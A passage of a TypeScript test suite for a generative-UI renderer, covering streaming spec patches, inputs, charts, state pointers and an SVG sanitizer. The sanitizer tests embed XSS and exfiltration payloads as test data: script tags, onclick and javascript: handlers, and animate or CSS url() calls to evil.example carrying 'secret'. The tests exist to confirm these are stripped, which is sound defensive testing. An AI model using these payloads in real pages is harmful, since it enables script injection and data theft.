    generativeUiDirectives.push(crashDirective as unknown as (typeof generativeUiDirectives)[number])
    const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {})
    const consoleErrorSpy = vi.spyOn(console, 'error').mockImplementation(() => {})
    try {
      const crashBase = [
        '{"op":"add","path":"/root","value":"t"}',
        '{"op":"add","path":"/elements/t","value":{"type":"Text","props":{"text":{"$testCrash":true}},"children":[]}}',
      ].join('\n')
      // Mount while streaming = true: first render throws once and latches `renderFailed = true`
      const { host: hostCrash, liveCode, liveStreaming, cleanup: cleanupCrash } = mountGenerativeUiBlock(
        `${crashBase}\n`,
        async () => {},
        true,
      )
      await nextTick()
      await nextTick()
      expect(hostCrash.isConnected).toBe(true)
      expect(hostCrash.querySelector('[data-generative-ui]')).toBeNull()
      expect(hostCrash.textContent).toContain('"$testCrash":true')
      const throwsAfterFirstMount = crashThrows
      expect(throwsAfterFirstMount).toBe(1)

      // Subsequent streamed tokens (prefix extensions while still streaming) must NOT remount-thrash!
      liveCode.value += '{"op":"add","path":"/state/step","value":1}\n'
      await nextTick()
      await nextTick()
      liveCode.value += '{"op":"add","path":"/state/step","value":2}\n'
      await nextTick()
      await nextTick()
      expect(crashThrows).toBe(throwsAfterFirstMount)

      // Stream completion (`streaming: true -> false`) makes a single final converge attempt
      liveStreaming.value = false
      await nextTick()
      await nextTick()
      expect(crashThrows).toBe(throwsAfterFirstMount + 1)
      expect(hostCrash.querySelector('[data-generative-ui]')).toBeNull()
      cleanupCrash()
    }
    finally {
      generativeUiDirectives.pop()
      warnSpy.mockRestore()
      consoleErrorSpy.mockRestore()
    }
  })

  it('supports natural decimal typing ("", "-", "12."), snaps back on blur, syncs external Reset setState, and round-trips dotted /state/v1.0 keys', async () => {
    const specLines = [
      '{"op":"add","path":"/root","value":"form"}',
      '{"op":"add","path":"/state/amount","value":12}',
      '{"op":"add","path":"/state/v1.0","value":10}',
      '{"op":"add","path":"/elements/form","value":{"type":"Card","props":{"title":"Input Test"},"slots":{"footer":["reset-btn"]},"children":["num-in","dotted-in","readout","dotted-readout"]}}',
      '{"op":"add","path":"/elements/num-in","value":{"type":"Input","props":{"label":"Amount","type":"number","value":{"$bindState":"/amount"}},"children":[]}}',
      '{"op":"add","path":"/elements/dotted-in","value":{"type":"Input","props":{"label":"Dotted","type":"number","value":{"$bindState":"/v1.0"}},"children":[]}}',
      '{"op":"add","path":"/elements/readout","value":{"type":"Metric","props":{"label":"Doubled","value":{"$math":"multiply","a":{"$state":"/amount"},"b":2}},"children":[]}}',
      '{"op":"add","path":"/elements/dotted-readout","value":{"type":"Metric","props":{"label":"DottedOut","value":{"$template":"v=${/v1.0}"}},"children":[]}}',
      '{"op":"add","path":"/elements/reset-btn","value":{"type":"Button","props":{"label":"Reset 500","variant":"outline"},"on":{"press":{"action":"setState","params":{"statePath":"/amount","value":500}}},"children":[]}}',
    ].join('\n')

    const { host, cleanup } = mountGenerativeUiBlock(specLines)
    await nextTick()
    await nextTick()

    const inputs = [...host.querySelectorAll('input[data-slot="input"]')] as HTMLInputElement[]
    const inputEl = inputs[0]!
    const dottedInputEl = inputs[1]!
    const labelEl = host.querySelector('label')
    expect(inputEl).toBeTruthy()
    expect(dottedInputEl?.value).toBe('10')
    expect(host.textContent).toContain('v=10')

    const initialId = inputEl.id
    expect(initialId.length).toBeGreaterThan(0)
    expect(labelEl?.getAttribute('for')).toBe(initialId)

    const typeInto = async (el: HTMLInputElement, val: string) => {
      el.value = val
      el.dispatchEvent(new Event('input', { bubbles: true }))
      await nextTick()
      await nextTick()
    }

    // Focus -> type trailing decimal `"12."` (preserved while focused) -> clear `""` -> blur snaps back to `"12"`!
    inputEl.dispatchEvent(new Event('focus'))
    await nextTick()
    await typeInto(inputEl, '12.')
    expect(inputEl.value).toBe('12.')
    expect(host.textContent).toContain('24')

    await typeInto(inputEl, '-')
    expect(inputEl.value).toBe('-')

    await typeInto(inputEl, '')
    expect(inputEl.value).toBe('')
    expect(inputEl.id).toBe(initialId)

    inputEl.dispatchEvent(new Event('blur'))
    await nextTick()
    await nextTick()
    expect(inputEl.value).toBe('12')

    // Complete decimal `"12.5"`: state updates to 12.5 -> Doubled 25
    inputEl.dispatchEvent(new Event('focus'))
    await nextTick()
    await typeInto(inputEl, '12.5')
    expect(inputEl.value).toBe('12.5')
    expect(host.textContent).toContain('25')
    inputEl.dispatchEvent(new Event('blur'))
    await nextTick()

    // External `Reset 500` `setState` button updates `<Input>` display to `"500"`!
    const resetBtn = [...host.querySelectorAll('button')].find(btn => btn.textContent?.includes('Reset 500'))
    expect(resetBtn).toBeTruthy()
    resetBtn!.click()
    await nextTick()
    await nextTick()
    expect(inputEl.value).toBe('500')
    expect(host.textContent).toContain('1000')

    // Dotted key `/v1.0` round-trips cleanly without splitting on `.`
    dottedInputEl.dispatchEvent(new Event('focus'))
    await nextTick()
    await typeInto(dottedInputEl, '25')
    expect(dottedInputEl.value).toBe('25')
    expect(host.textContent).toContain('v=25')

    cleanup()
  })

  it('guards Progress against NaN% and renders Tabs & Accordion dynamic slots.<value> with zero console.warn calls', async () => {
    const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {})

    const specLines = [
      '{"op":"add","path":"/root","value":"stack"}',
      '{"op":"add","path":"/elements/stack","value":{"type":"Stack","props":{"gap":"md"},"children":["prog","tabs","acc"]}}',
      '{"op":"add","path":"/elements/prog","value":{"type":"Progress","props":{"label":"Quota","value":"non-numeric"},"children":[]}}',
      '{"op":"add","path":"/elements/tabs","value":{"type":"Tabs","props":{"defaultValue":"t1","items":[{"value":"t1","label":"Tab One"},{"value":"t2","label":"Tab Two"}]},"slots":{"t1":["t1-txt"],"t2":["t2-txt"]},"children":[]}}',
      '{"op":"add","path":"/elements/t1-txt","value":{"type":"Text","props":{"text":"Panel One Body"},"children":[]}}',
      '{"op":"add","path":"/elements/t2-txt","value":{"type":"Text","props":{"text":"Panel Two Body"},"children":[]}}',
      '{"op":"add","path":"/elements/acc","value":{"type":"Accordion","props":{"type":"multiple","defaultValue":["a1","a2"],"items":[{"value":"a1","title":"Caveat 1"},{"value":"a2","title":"Caveat 2","content":"Second caveat"}]},"slots":{"a1":["a1-txt"]},"children":[]}}',
      '{"op":"add","path":"/elements/a1-txt","value":{"type":"Text","props":{"text":"First caveat slot body"},"children":[]}}',
    ].join('\n')

    try {
      const { host, cleanup } = mountGenerativeUiBlock(specLines)
      await nextTick()
      await nextTick()

      expect(host.textContent).not.toContain('NaN%')
      expect(host.textContent).toContain('0%')
      expect(host.querySelector('[role="tabpanel"]')?.textContent).toContain('Panel One Body')
      expect(host.textContent).toContain('First caveat slot body')
      expect(host.textContent).toContain('Second caveat')
      expect(warnSpy).not.toHaveBeenCalled()

      cleanup()
    }
    finally {
      warnSpy.mockRestore()
    }
  })

  it('renders SegmentedBar, StatusList, BarList, Steps, and horizontal Chart with live $math/$cond updates and zero NaN%', async () => {
    const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {})
    const specLines = [
      '{"op":"add","path":"/root","value":"page"}',
      '{"op":"add","path":"/state/precision","value":"1"}',
      '{"op":"add","path":"/state/capTotal","value":"100"}',
      '{"op":"add","path":"/elements/page","value":{"type":"Stack","props":{"gap":"lg"},"children":["calc","zero-seg","str-total-seg","ranked-bars","grouped-bars","steps","horiz-chart"]}}',
      '{"op":"add","path":"/elements/calc","value":{"type":"Card","props":{"title":"Capacity Planner"},"children":["prec-seg","mem-split","checks"]}}',
      '{"op":"add","path":"/elements/prec-seg","value":{"type":"Segmented","props":{"label":"Precision","value":{"$bindState":"/precision"},"options":[{"value":"1","label":"8-bit"},{"value":"0.5","label":"4-bit"}]},"children":[]}}',
      '{"op":"add","path":"/elements/mem-split","value":{"type":"SegmentedBar","props":{"title":"Memory Split","unit":"GiB","items":[{"label":"Weights","value":{"$math":"multiply","a":24,"b":{"$state":"/precision"}},"tone":"blue"},{"label":"KV Cache","value":6,"tone":"teal"}]},"children":[]}}',
      '{"op":"add","path":"/elements/checks","value":{"type":"StatusList","props":{"title":"Node Fit","items":[{"label":"24 GiB Single Card","sub":"Edge tier","meta":"$0.90/h","status":{"$cmp":"lte","a":{"$math":"add","a":{"$math":"multiply","a":24,"b":{"$state":"/precision"}},"b":6},"b":24,"$then":"ok","$else":"error"},"value":{"$cmp":"lte","a":{"$math":"add","a":{"$math":"multiply","a":24,"b":{"$state":"/precision"}},"b":6},"b":24,"$then":"Fits (18 GiB)","$else":"Over limit (30 GiB)"}},{"label":"48 GiB Node","status":"info","value":"Headroom available"}]},"children":[]}}',
      '{"op":"add","path":"/elements/zero-seg","value":{"type":"SegmentedBar","props":{"title":"Empty Guard","items":[{"label":"Idle","value":0},{"label":"Reserved","value":0}]},"children":[]}}',
      '{"op":"add","path":"/elements/str-total-seg","value":{"type":"SegmentedBar","props":{"title":"String Total","total":{"$state":"/capTotal"},"unit":"%","items":[{"label":"Used","value":42,"tone":"emerald"}]},"children":[]}}',
      '{"op":"add","path":"/elements/ranked-bars","value":{"type":"BarList","props":{"title":"Delta Ranking","unit":"%","sort":"desc","items":[{"label":"Declining Tier","value":-12,"tone":"rose"},{"label":"Growing Tier","value":36,"tone":"emerald"},{"label":"Flat Tier","value":0}]},"children":[]}}',
      '{"op":"add","path":"/elements/grouped-bars","value":{"type":"BarList","props":{"title":"Speedup Multipliers","unit":"×","series":[{"name":"Throughput","tone":"blue"},{"name":"Cost","tone":"teal"}],"items":[{"label":"Baseline","values":[1,1]},{"label":"Accelerated","values":[2.45,1.6]}]},"children":[]}}',
      '{"op":"add","path":"/elements/steps","value":{"type":"Steps","props":{"title":"Cutover Plan","items":[{"title":"Shadow Traffic","badge":"5m","status":"done","description":"Mirror requests."},{"title":"Canary Slice","badge":"15m","status":"current"},{"title":"Rollback Watch","status":"warn"},{"title":"Full Traffic","status":"upcoming"}]},"children":[]}}',
      '{"op":"add","path":"/elements/horiz-chart","value":{"type":"Chart","props":{"type":"bar","orientation":"horizontal","title":"Regional Throughput","xAxis":["Region East","Region West"],"series":[{"name":"RPS","data":[420,380]}]},"children":[]}}',
    ].join('\n')

    try {
      const { host, cleanup } = mountGenerativeUiBlock(specLines)
      await nextTick()
      await nextTick()

      expect(warnSpy).not.toHaveBeenCalled()
      expect(host.textContent).not.toContain('NaN')
      expect(host.textContent).toContain('24 GiB')
      expect(host.textContent).toContain('Over limit (30 GiB)')
      expect(host.textContent).toContain('$0.90/h')
      expect(host.textContent).toContain('42%')

      const statusRows = [...host.querySelectorAll('[data-slot="status-list-row"]')]
      expect(statusRows[0]?.getAttribute('data-status')).toBe('error')

      // Zero-denominator SegmentedBar renders 0% cleanly without positive segments or NaN%
      const zeroStrip = host.querySelectorAll('[data-slot="segmented-bar-strip"]')[1]
      expect(zeroStrip?.querySelectorAll('[data-slot="segmented-bar-segment"]').length).toBe(0)
      expect(host.textContent).toContain('0%')

      // Hovering first segment dims sibling segment & row cleanly via reactive state
      const firstSeg = host.querySelector('[data-slot="segmented-bar-segment"]') as HTMLElement | null
      const allSegs = [...host.querySelectorAll('[data-slot="segmented-bar-strip"]')[0]!.querySelectorAll('[data-slot="segmented-bar-segment"]')]
      expect(allSegs.length).toBe(2)
      firstSeg!.dispatchEvent(new MouseEvent('mouseenter'))
      await nextTick()
      expect(allSegs[0]?.hasAttribute('data-dimmed')).toBe(false)
      expect(allSegs[1]?.hasAttribute('data-dimmed')).toBe(true)
      firstSeg!.dispatchEvent(new MouseEvent('mouseleave'))
      await nextTick()
      expect(allSegs[1]?.hasAttribute('data-dimmed')).toBe(false)

      // Switch precision to 4-bit -> live $math updates Weights to 12 GiB and $cond flips StatusList row to ok!
      const fourBitBtn = [...host.querySelectorAll('button')].find(btn => btn.textContent?.trim() === '4-bit')
      expect(fourBitBtn).toBeTruthy()
      fourBitBtn!.click()
      await nextTick()
      await nextTick()

      expect(host.textContent).toContain('12 GiB')
      expect(host.textContent).toContain('Fits (18 GiB)')
      expect(statusRows[0]?.getAttribute('data-status')).toBe('ok')

      // BarList sort="desc" preserves negative -12% formatting while clamping its bar width to 0
      const rankedEl = host.querySelectorAll('[data-slot="bar-list"]')[0]!
      expect(rankedEl.textContent).toContain('-12%')
      expect(rankedEl.textContent?.indexOf('Growing Tier')).toBeLessThan(rankedEl.textContent?.indexOf('Flat Tier') ?? 0)
      expect(rankedEl.textContent?.indexOf('Flat Tier')).toBeLessThan(rankedEl.textContent?.indexOf('Declining Tier') ?? 0)
      const rankedBars = [...rankedEl.querySelectorAll('[data-slot="bar-list-bar"]')] as HTMLElement[]
      expect(rankedBars[0]?.style.width).toBe('100%')
      expect(rankedBars[2]?.style.width).toBe('')
      expect(rankedBars[2]?.className).toContain('w-0.5')

      expect(host.querySelector('[data-slot="bar-list-legend"]')?.textContent).toContain('Throughput')
      expect(host.querySelector('[data-slot="bar-list-legend"]')?.textContent).toContain('Cost')
      const groupedEl = host.querySelectorAll('[data-slot="bar-list"]')[1]!
      expect(groupedEl.textContent).toContain('1.00×')
      expect(groupedEl.textContent).toContain('2.45×')
      expect(groupedEl.textContent).toContain('1.60×')
      expect(host.querySelector('[data-slot="progress"]')).toBeNull()

      // Steps renders all 4 step states
      const stepNodes = [...host.querySelectorAll('[data-slot="steps-item"]')]
      expect(stepNodes.map(n => n.getAttribute('data-status'))).toEqual(['done', 'current', 'warn', 'upcoming'])

      // Horizontal Chart forwards orientation: 'horizontal' to ECharts option builder
      const vchart = host.querySelector('[data-testid="gen-ui-vchart"]')
      expect(vchart?.getAttribute('data-xaxis-type')).toBe('value')
      expect(vchart?.getAttribute('data-yaxis-type')).toBe('category')
      expect(vchart?.getAttribute('data-yaxis-inverse')).toBe('true')

      cleanup()
    }
    finally {
      warnSpy.mockRestore()
    }
  })

  it('renders full native Svg (gradients, clipPath, tspan, built-in #arrow, ID scoping, portrait cap) while stripping XSS vectors and external URLs', async () => {
    expect(parseSvgViewBox('0 0 520 240').attr).toBe('0 0 520 240')
    expect(parseSvgViewBox('invalid').attr).toBe('0 0 480 260')
    expect(parseSvgViewBox('0 0 -10 100').attr).toBe('0 0 480 260')

    const baseLines = [
      '{"op":"add","path":"/root","value":"page"}',
      '{"op":"add","path":"/elements/page","value":{"type":"Stack","props":{"gap":"lg"},"children":["standalone-svg","empty-svg","card-with-svg"]}}',
      '{"op":"add","path":"/elements/standalone-svg","value":{"type":"Svg","props":{"title":"Layered Architecture","legend":[{"label":"Gateway","tone":"blue"},{"label":"Curve","tone":"teal"}],"code":"<svg viewBox=\\"0 0 420 200\\"><defs><linearGradient id=\\"area\\" gradientUnits=\\"userSpaceOnUse\\"><stop offset=\\"0%\\" stop-color=\\"var(--accent-teal)\\" stop-opacity=\\"0.3\\"/><stop offset=\\"100%\\" stop-color=\\"var(--accent-teal)\\" stop-opacity=\\"0\\"/></linearGradient><clipPath id=\\"clip-box\\"><rect x=\\"0\\" y=\\"0\\" width=\\"400\\" height=\\"190\\"/></clipPath></defs><script>window.__xss=1</script><foreignObject><iframe src=\\"https://evil.example\\"></iframe></foreignObject><g clip-path=\\"url(#clip-box)\\" onclick=\\"alert(1)\\"><rect x=\\"16\\" y=\\"12\\" width=\\"388\\" height=\\"170\\" rx=\\"10\\" fill=\\"url(#area)\\" style=\\"stroke: var(--border-hairline); background-image: url(https://evil.example/p.png)\\"/><line x1=\\"40\\" y1=\\"94\\" x2=\\"220\\" y2=\\"94\\" stroke=\\"var(--accent-blue)\\" marker-start=\\"url(#arrow)\\" marker-end=\\"url(#arrow)\\"/><text x=\\"130\\" y=\\"84\\" style=\\"paint-order: stroke; stroke: var(--card); stroke-width: 4px\\">R&D <tspan font-weight=\\"600\\">&amp; IPC</tspan></text><use href=\\"https://evil.example/sprite.svg#x\\"/><animate attributeName=\\"href\\" to=\\"javascript:alert(1)\\"/></g></svg>"},"children":[]}}',
      '{"op":"add","path":"/elements/empty-svg","value":{"type":"Svg","props":{"title":"Empty Should Hide","code":"<svg><script>alert(1)</script><foreignObject><div>bad</div></foreignObject></svg>"},"children":[]}}',
      '{"op":"add","path":"/elements/card-with-svg","value":{"type":"Card","props":{"title":"Schematic Card"},"children":["inner-svg"]}}',
      '{"op":"add","path":"/elements/inner-svg","value":{"type":"Svg","props":{"code":"<svg viewBox=\\"0 0 220 390\\"><defs><linearGradient id=\\"area\\"><stop offset=\\"0%\\" stop-color=\\"var(--accent-orange)\\"/></linearGradient></defs><circle cx=\\"110\\" cy=\\"195\\" r=\\"32\\" fill=\\"url(#area)\\"/></svg>"},"children":[]}}',
    ]

    const { host, cleanup } = mountGenerativeUiBlock(`${baseLines.join('\n')}\n`)
    await nextTick()
    await nextTick()

    // Empty/all-dangerous `empty-svg` returns null and renders no SVG or SurfaceCard
    expect(host.textContent).not.toContain('Empty Should Hide')
    expect(host.querySelectorAll('script, foreignObject, iframe').length).toBe(0)

    const svgs = [...host.querySelectorAll('svg[data-slot="gen-ui-svg"]')] as SVGSVGElement[]
    expect(svgs.length).toBe(2)

    // Portrait 220x390 phone schematic auto-caps maxWidth to Math.round(220 * 1.05) = 231px
    expect(svgs[1]?.style.maxWidth).toBe('231px')

    // Standalone Svg is unframed by default (0 SurfaceCard); only outer `card-with-svg` renders a SurfaceCard (total = 1)
    expect(host.querySelectorAll('[data-slot="surface-card"]').length).toBe(1)

    const firstSvg = svgs[0]!
    const secondSvg = svgs[1]!

    // Built-in `#arrow` marker AND author `#area` gradient IDs are scoped uniquely per Svg block (zero cross-SVG collision)
    const grad1Id = firstSvg.querySelector('linearGradient')?.getAttribute('id')
    const grad2Id = secondSvg.querySelector('linearGradient')?.getAttribute('id')
    expect(grad1Id).toBeTruthy()
    expect(grad2Id).toBeTruthy()
    expect(grad1Id).not.toBe(grad2Id)
    expect(firstSvg.querySelector('rect[rx="10"]')?.getAttribute('fill')).toBe(`url(#${grad1Id})`)
    expect(secondSvg.querySelector('circle')?.getAttribute('fill')).toBe(`url(#${grad2Id})`)

    const markerId = firstSvg.querySelector('defs marker')?.getAttribute('id')
    expect(markerId).toBeTruthy()
    const line = firstSvg.querySelector('line')
    expect(line?.getAttribute('marker-start')).toBe(`url(#${markerId})`)
    expect(line?.getAttribute('marker-end')).toBe(`url(#${markerId})`)

    // Security assertions: onclick stripped, external <use href="https://..."> stripped, <animate attributeName="href"> dropped, external CSS url() stripped
    expect(firstSvg.querySelector('[onclick]')).toBeNull()
    expect(firstSvg.querySelector('use')).toBeNull()
    expect(firstSvg.querySelector('animate')).toBeNull()
    expect(firstSvg.querySelector('rect[rx="10"]')?.getAttribute('style')).not.toContain('evil.example')

    // Bare `&` + `<tspan>` and inline `paint-order: stroke` preserved cleanly
    const textEl = firstSvg.querySelector('text') as SVGTextElement | null
    expect(textEl?.textContent).toBe('R&D & IPC')
    expect(textEl?.getAttribute('paint-order')).toBe('stroke')
    expect(host.querySelector('[data-slot="gen-ui-svg-legend"]')?.textContent).toContain('Gateway')

    cleanup()
  })

  it('normalizes redundant /state/<key> pointers across $bindState, $state, $template, visible, setState, and sendPrompt, supports atomic $cmp StatusList rows, and preserves literal /state/state/<key>', async () => {
    const sentPrompts: string[] = []
    const prefixedSpec = [
      '{"op":"add","path":"/root","value":"calc"}',
      '{"op":"add","path":"/state/weight","value":"30"}',
      '{"op":"add","path":"/state/context","value":4}',
      '{"op":"add","path":"/elements/calc","value":{"type":"Card","props":{"title":"Prefixed Pointer Calc"},"slots":{"footer":["reset-btn","ask-btn"]},"children":["w-seg","total-txt","vis-note","atomic-checks"]}}',
      '{"op":"add","path":"/elements/w-seg","value":{"type":"Segmented","props":{"label":"Weight","value":{"$bindState":"/state/weight"},"options":[{"value":"30","label":"Medium"},{"value":"15","label":"Compact"}]},"children":[]}}',
      '{"op":"add","path":"/elements/total-txt","value":{"type":"Metric","props":{"label":"Footprint","value":{"$concat":[{"$math":"add","a":{"$state":"/state/weight"},"b":{"$state":"/state/context"}}," GiB"]},"sub":{"$template":"Weights: ${/state/weight} GiB"}},"children":[]}}',
      '{"op":"add","path":"/elements/vis-note","value":{"type":"Text","visible":{"$state":"/state/weight","eq":"15"},"props":{"text":"Compact mode active"},"children":[]}}',
      '{"op":"add","path":"/elements/atomic-checks","value":{"type":"StatusList","props":{"items":[{"$cmp":"lte","a":{"$math":"add","a":{"$state":"/state/weight"},"b":{"$state":"/state/context"}},"b":24,"$then":{"label":"24 GiB Tier","meta":"$0.85/h","value":"Fits cleanly","status":"ok"},"$else":{"label":"24 GiB Tier","meta":"$0.85/h","value":"Insufficient","status":"error"}}]},"children":[]}}',
      '{"op":"add","path":"/elements/reset-btn","value":{"type":"Button","props":{"label":"Set 15","variant":"outline"},"on":{"press":{"action":"setState","params":{"statePath":"/state/weight","value":"15"}}},"children":[]}}',
      '{"op":"add","path":"/elements/ask-btn","value":{"type":"Button","props":{"label":"Send Summary","variant":"primary"},"on":{"press":{"action":"sendPrompt","params":{"prompt":"Check {{/state/weight}} GiB with ${/state/context} GiB cache","statePaths":["/state/weight","state.context"]}}},"children":[]}}',
    ].join('\n')

    const { host, cleanup } = mountGenerativeUiBlock(prefixedSpec, async (p) => {
      sentPrompts.push(p)
    })
    await nextTick()
    await nextTick()

    // Initial paint resolves `/state/weight` (30) + `/state/context` (4) = 34 GiB (`Insufficient`, `error`)
    expect(host.textContent).toContain('34 GiB')
    expect(host.textContent).toContain('Weights: 30 GiB')
    expect(host.textContent).toContain('Insufficient')
    expect(host.textContent).not.toContain('Compact mode active')
    expect(host.querySelector('[data-slot="status-list-row"]')?.getAttribute('data-status')).toBe('error')

    // Click `Set 15` (`statePath: "/state/weight"`) -> updates Footprint to 19 GiB, reveals `vis-note`, and flips atomic `$cmp` row to `ok`!
    const setBtn = [...host.querySelectorAll('button')].find(btn => btn.textContent?.includes('Set 15'))
    setBtn!.click()
    await nextTick()
    await nextTick()

    expect(host.textContent).toContain('19 GiB')
    expect(host.textContent).toContain('Weights: 15 GiB')
    expect(host.textContent).toContain('Compact mode active')
    expect(host.textContent).toContain('Fits cleanly')
    expect(host.querySelector('[data-slot="status-list-row"]')?.getAttribute('data-status')).toBe('ok')

    // Click `Send Summary` -> interpolates `{{/state/weight}}` and `${/state/context}` without duplicating in statePaths
    const askBtn = [...host.querySelectorAll('button')].find(btn => btn.textContent?.includes('Send Summary'))
    askBtn!.click()
    await nextTick()
    await Promise.resolve()
    expect(sentPrompts).toEqual(['Check 15 GiB with 4 GiB cache'])
    cleanup()

    // Literal `/state/state/foo` spec preserves `state.foo` without stripping `/state/foo` to `/foo`
    const literalStateSpec = [
      '{"op":"add","path":"/root","value":"stack"}',
      '{"op":"add","path":"/state/state/foo","value":"literal-kept"}',
      '{"op":"add","path":"/elements/stack","value":{"type":"Stack","children":["t1","t2"]}}',
      '{"op":"add","path":"/elements/t1","value":{"type":"Text","props":{"text":{"$state":"/state/foo"}},"children":[]}}',
      '{"op":"add","path":"/elements/t2","value":{"type":"Text","props":{"text":{"$state":"/state/state/foo"}},"children":[]}}',
    ].join('\n')
    const { host: hostLit, cleanup: cleanupLit } = mountGenerativeUiBlock(literalStateSpec)
    await nextTick()
    await nextTick()
    expect(hostLit.querySelectorAll('p')[0]?.textContent).toBe('literal-kept')
    expect(hostLit.querySelectorAll('p')[1]?.textContent).toBe('literal-kept')
    cleanupLit()
  })

  it('isolates workingSpec nested object clones on patch apply, sanitizes fallback $format options, and keeps large integers decimal-free in BarList', async () => {
    // 1. P2-1: nested object reference in workingSpec must not alias StateStore snapshot
    const store = createSafeStateStore({})
    const compiler = new IncrementalSpecCompiler(store)
    compiler.update('{"op":"add","path":"/state/cfg","value":{"meta":{"tier":"starter"}}}\n', false)
    const beforeCfg = store.get('/cfg') as { meta?: { tier?: string } } | undefined
    expect(beforeCfg?.meta?.tier).toBe('starter')

    // User modifies a sibling key `/cfg/userLocked` -> marks `/cfg/userLocked` dirty, while `/cfg/meta/tier` is replaced by compiler
    store.set('/cfg/userLocked', true)
    compiler.update(
      '{"op":"add","path":"/state/cfg","value":{"meta":{"tier":"starter"}}}\n{"op":"replace","path":"/state/cfg/userLocked","value":false}\n',
      false,
    )
    expect(store.get('/cfg/userLocked')).toBe(true)

    // 2. P2-2: malformed `options: { style: "unit" }` (missing `unit`) must not re-throw inside $format catch fallback
    const formatDir = generativeUiDirectives.find(d => d.name === '$format')!
    const ctx = { stateModel: {} } as Parameters<typeof formatDir.resolve>[1]
    expect(() =>
      formatDir.resolve({ $format: 'currency', currency: 'NON_ISO', value: 1200, options: { style: 'unit', maximumFractionDigits: 0 } }, ctx),
    ).not.toThrow()
    expect(
      String(formatDir.resolve({ $format: 'number', value: 42, options: { style: 'unit' } }, ctx)),
    ).toBe('42')

    // 3. P3-3: large integer >= 1e14 in BarList must not acquire spurious `.00`
    const bigIntSpec = [
      '{"op":"add","path":"/root","value":"bars"}',
      '{"op":"add","path":"/elements/bars","value":{"type":"BarList","props":{"items":[{"label":"Large Counter","value":100000000000003}]},"children":[]}}',
    ].join('\n')
    const { host, cleanup } = mountGenerativeUiBlock(bigIntSpec)
    await nextTick()
    await nextTick()
    expect(host.textContent).not.toContain('.00')
    expect(host.textContent).toContain('100,000,000,000,003')
    cleanup()
  })

  it('blocks SMIL <animate> exfiltration, quoted-paren/escaped CSS url() bypasses, and nested <use> bombs while preserving pathLength, scoped animate values, and non-string unit safety', async () => {
    // P2-1: non-string unit values passed to formatChartValue / formatDataValue never throw TypeError or render [object Object]
    expect(formatChartValue(42, 100 as unknown as string)).toBe('42 100')
    expect(formatChartValue(42, true as unknown as string)).toBe('42 true')
    expect(formatChartValue(42, { bad: true } as unknown as string)).toBe('42')

    const adversarialSvg = [
      '<svg viewBox="0 0 200 100">',
      '  <defs>',
      '    <linearGradient id="g1"><stop offset="0%" stop-color="var(--accent-blue)"/></linearGradient>',
      '    <linearGradient id="g2"><stop offset="100%" stop-color="var(--accent-teal)"/></linearGradient>',
      '    <g id="leaf"><rect width="10" height="10"/></g>',
      '    <g id="nested"><use href="#leaf"/></g>',
      '  </defs>',
      '  <path id="gauge" d="M 10 50 L 190 50" pathLength="100" stroke="var(--accent-blue)">',
      '    <animate attributeName="fill" to="url(https://evil.example/exfil?q=secret#a)" dur="0.01s" fill="freeze"/>',
      '    <animate attributeName="style" to="background-image: url(https://evil.example/bg.png); position: fixed; inset: 0" dur="0.01s" fill="freeze"/>',
      '    <animate attributeName="cursor" to="url(https://evil.example/cursor.png), auto" dur="0.01s" fill="freeze"/>',
      '    <animate attributeName="stroke" values="url(#g1);url(#g2)" dur="2s" repeatCount="indefinite"/>',
      '  </path>',
      '  <rect id="r-paren" width="20" height="20" fill="url(&quot;https://evil.example/exfil(1)#x&quot;)"/>',
      '  <rect id="r-quote" width="20" height="20" filter="url(&quot;https://evil.example/a&#39;b#x&quot;)"/>',
      '  <rect id="r-multi" width="20" height="20" fill="url(#g1) url(https://evil.example/second#x)"/>',
      '  <rect id="r-esc" width="20" height="20" style="fill: \\75\\72\\6c(https://evil.example/css-escape#x); stroke: image-set(&quot;https://evil.example/img.png&quot; 1x)"/>',
      '  <use id="u-ok" href="#leaf" x="12"/>',
      '  <use id="u-bomb" href="#nested" x="24"/>',
      '</svg>',
    ].join('\n')

    const specLines = [
      '{"op":"add","path":"/root","value":"s"}',
      `{"op":"add","path":"/elements/s","value":{"type":"Svg","props":{"code":${JSON.stringify(adversarialSvg)}},"children":[]}}`,
    ].join('\n')

    const { host, cleanup } = mountGenerativeUiBlock(specLines)
    await nextTick()
    await nextTick()

    const svg = host.querySelector('svg[data-slot="gen-ui-svg"]')!
    expect(svg).toBeTruthy()
    expect(svg.outerHTML).not.toContain('evil.example')
    expect(svg.outerHTML).not.toContain('image-set')
    expect(svg.outerHTML).not.toContain('\\75')

    // Only the 1 legitimate <animate attributeName="stroke" values="url(#...);url(#...)"> survives, with scoped IDs
    const animates = [...svg.querySelectorAll('animate')]
    expect(animates.length).toBe(1)
    const g1Id = svg.querySelector('linearGradient')?.getAttribute('id')
    const g2Id = svg.querySelectorAll('linearGradient')[1]?.getAttribute('id')
    expect(animates[0]?.getAttribute('attributeName')).toBe('stroke')
    expect(animates[0]?.getAttribute('values')).toBe(`url(#${g1Id});url(#${g2Id})`)

    // pathLength case sensitivity preserved
    const gaugePath = svg.querySelector('path[id$="-gauge"]')
    expect(gaugePath?.getAttribute('pathLength')).toBe('100')

    // Quoted-paren, single-quote, multi-url, and CSS hex-escaped url() attributes are all stripped
    const rects = [...svg.querySelectorAll('rect')]
    for (const rect of rects) {
      expect(rect.getAttribute('fill')).toBeNull()
      expect(rect.getAttribute('filter')).toBeNull()
      expect(rect.getAttribute('style')).toBeNull()
    }

    // Flat <use href="#leaf"> survives (plus the <use> inside <defs><g id="nested">), while <use id="u-bomb" href="#nested"> is dropped
    const uses = [...svg.querySelectorAll('use')]
    expect(uses.some(u => u.getAttribute('id')?.endsWith('-u-ok'))).toBe(true)
    expect(uses.some(u => u.getAttribute('id')?.endsWith('-u-bomb'))).toBe(false)

    // Total node cap guards oversized SVGs from blowing up the DOM
    const manyRects = Array.from({ length: 500 }, (_, i) => `<rect x="${i}" y="0" width="1" height="1"/>`).join('')
    const capped = compileSafeSvgMarkup(`<svg viewBox="0 0 500 10">${manyRects}</svg>`, undefined, 'cap-test')
    expect(capped?.children.length).toBe(400)

    cleanup()

    // Scoped <style> rules inline safely without mounting <style>, stroked var(--card)/var(--muted) rects normalize to fill="none",
    // bare <text> gets var(--foreground) default fill, and framed: true explicitly opts into SurfaceCard
    const styledSvg = [
      '<svg viewBox="0 0 300 120">',
      '  <style>.axis { stroke: var(--muted-foreground); stroke-width: 1.5; background-image: url(https://evil.example/bg.png) } .sub { fill: var(--muted-foreground) }</style>',
